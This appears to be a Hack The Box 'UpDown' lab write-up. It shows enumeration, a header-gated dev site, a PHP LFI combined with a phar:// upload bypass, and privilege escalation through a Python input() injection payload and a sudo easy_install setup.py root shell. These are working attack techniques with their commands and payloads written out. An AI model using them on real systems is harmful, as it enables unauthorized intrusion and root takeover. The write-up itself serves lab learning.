# HTB UpDown

IP: 10.129.227.227

Nmap:

```
PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 63 OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 9e:1f:98:d7:c8:ba:61:db:f1:49:66:9d:70:17:02:e7 (RSA)
|   256 c2:1c:fe:11:52:e3:d7:e5:f7:59:18:6b:68:45:3f:62 (ECDSA)
|_  256 5f:6e:12:67:0a:66:e8:e2:b7:61:be:c4:14:3a:d3:8e (ED25519)
80/tcp open  http    syn-ack ttl 63 Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Is my Website up ?
|_http-server-header: Apache/2.4.41 (Ubuntu)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

# Website

![](<images/Pasted image 20261222181157.png>)

fairly simple website, from fuzzing we can find directory /dev but its empty for us right now, from this website we can try a couple of things, as we can see that its asking us to input a web domain to check if its up, we can start a python server and see if it'll reach us and it does


![](<images/Pasted image 20261222182005.png>)

i tried giving it a cmd.php and see if we possibly had file upload but doesn't look like it, with the debug mode on it just spits out the http response back to us, going back to fuzzing we can fuzz for subdomains and we can find dev.siteisup.htb

![](<images/Pasted image 20261222182147.png>)

![](<images/Pasted image 20261222182209.png>)

it looks like all we have to work with is just the main website, we can check if theres XSS on the main website but we dont and we get a funny message.

![](<images/Pasted image 20261222182355.png>)


doing more enumeration we can see that the /dev has some interesting directories

![](<images/Pasted image 20261222183313.png>)

its a bad screenshot but we can see that its exposing a .git directory, we can navigate to it and see what we can find 

![](<images/Pasted image 20261222183437.png>)

just by clicking around I wasnt able to find anything useful but we can use a tool called git-dumper to dump the .git directory and see if we get more stuff, I dont think so but we can still try, and we actually did miss a file just from clicking around, git-dumper dumped a .htaccess file.

![](<images/Pasted image 20261222184512.png>)

from it, its telling use how we can access the dev subdomain we need the special header 'only4dev'

![](<images/Pasted image 20261222184707.png>)

we can intercept the request on burp and add the header ourselves

![](<images/Pasted image 20261222184843.png>)

we see that we got a file upload, and looking back at the .git dump we can actually see the code that handles this upload we can read it and find how we can take advantage of it.

2 specific files are vulnerable here, index.php and checker.php

## Index.php

```php
define("DIRECTACCESS",false);
$page=$_GET['page'];
if($page && !preg_match("/bin|usr|home|var|etc/i",$page)){
    include($_GET['page'] . ".php");   // <-- vulnerable line
}else{
    include("checker.php");
}
```

The page GET parameter is fully controlled by the user and is passed directly into PHP's include() function, which loads a file and executes any PHP code inside it. The developer tried to secure it in two ways, but neither is sufficient:

1. Incomplete blacklist: The regex only rejects input containing bin, usr, home, var or etc. This blocks obvious paths such as /etc/passwd, but not PHP stream wrappers such as php:// and phar://.
2. Forced .php extension: Appending .php limits which files can be included, but wrappers can work with it. For example, phar:// can reach a .php file stored inside an uploaded archive.

As a result, we can read the application's PHP source code and, when combined with a file upload, execute arbitrary code on the server.


##  Checker.php

```php
$file = $_FILES['file']['name'];
$ext = getExtension($file);
if(preg_match("/php|php[0-9]|html|py|pl|phtml|zip|rar|gz|gzip|tar/i",$ext)){  // <-- incomplete blacklist
    die("Extension not allowed!");
}
$dir = "uploads/".md5(time())."/";                                  // <-- predictable, in web root
$final_path = $dir.$file;
move_uploaded_file($_FILES['file']['tmp_name'], "{$final_path}");   // <-- content never checked
// ... every URL in the file is requested ...
@unlink($final_path);
```

The application decides whether an upload is safe using only its extension, which the user controls.

1. Incomplete blacklist: .phar is not blocked, and a ZIP archive renamed to .jpg is accepted.
2. No content validation: The file's contents are never checked, so an archive containing PHP code is stored as is.
3. Predictable location: Files are saved in the web root, in a directory named after the MD5 of the current Unix timestamp.
4. Unreliable deletion: The file is removed only after all URLs are processed. A slow URL delays this, and a fatal error prevents it entirely.

Combined with the LFI in index.php, an attacker can load the archive through phar:// and execute the PHP code inside it.


# Exploit

to exploit these vulnerabilities is fairly simple, we need 2 files our shell file and a urls.txt file, the url file can just be a our IP it is only used to get past the checker we can then use zip to compress both files into a .png file 

```bash
zip -0 pwned.jpg shell.php urls.txt
```

![](<images/Pasted image 20261222194612.png>)

we can upload it, then navigate to the /uploads directory to find our file

![](<images/Pasted image 20261222194657.png>)

we then need to grab that md5 hash and use the LFI vulnerability to execute our payload and get a shell

![](<images/Pasted image 20261222195226.png>)

![](<images/Pasted image 20261222195334.png>)


Privesc

doing some enumeration on the box, we can find the directory of the developer user, in it we can see there's a /dev directory that we can access, in it we can find two files, a siteisup and a siteisup_test.py

we can take a look at the test code and see how we can manipulate it to get control of the developer account:

```python
import requests

url = input("Enter URL here:")
page = requests.get(url)
if page.status_code == 200:
        print "Website is up"
else:
        print "Website is down"
```

we can see that there is no sanitation for the user input, we can can input any python code and have it executed as the developer user.

payload:

```python
__import__('os').system('/bin/bash')
```

![](<images/Pasted image 20261222205657.png>)

now we move to take control of root.


and we get a easy win by running sudo -l and we can see what our user can run as root

![](<images/Pasted image 20261222210423.png>)

we can read the script and see how can exploit it.

```python
#!/usr/bin/python
# -*- coding: utf-8 -*-
import re
import sys
from setuptools.command.easy_install import main
if __name__ == '__main__':
    sys.argv[0] = re.sub(r'(-script\.pyw|\.exe)?$', '', sys.argv[0])
    sys.exit(main())
```

doing some research we can actually see that GTFObins has a way we can exploit this script

![](<images/Pasted image 20261222210943.png>)

this is a fairly simple exploit all we have to do is create malicious python scripts and have the easy install execute it for us as root

payload:
```bash
echo 'import os; os.system("exec /bin/sh </dev/tty >/dev/tty 2>/dev/tty")' > setup.py
```

```bash
sudo /usr/local/bin/easy_install .
```

and we get root

![](<images/Pasted image 20261222211301.png>)


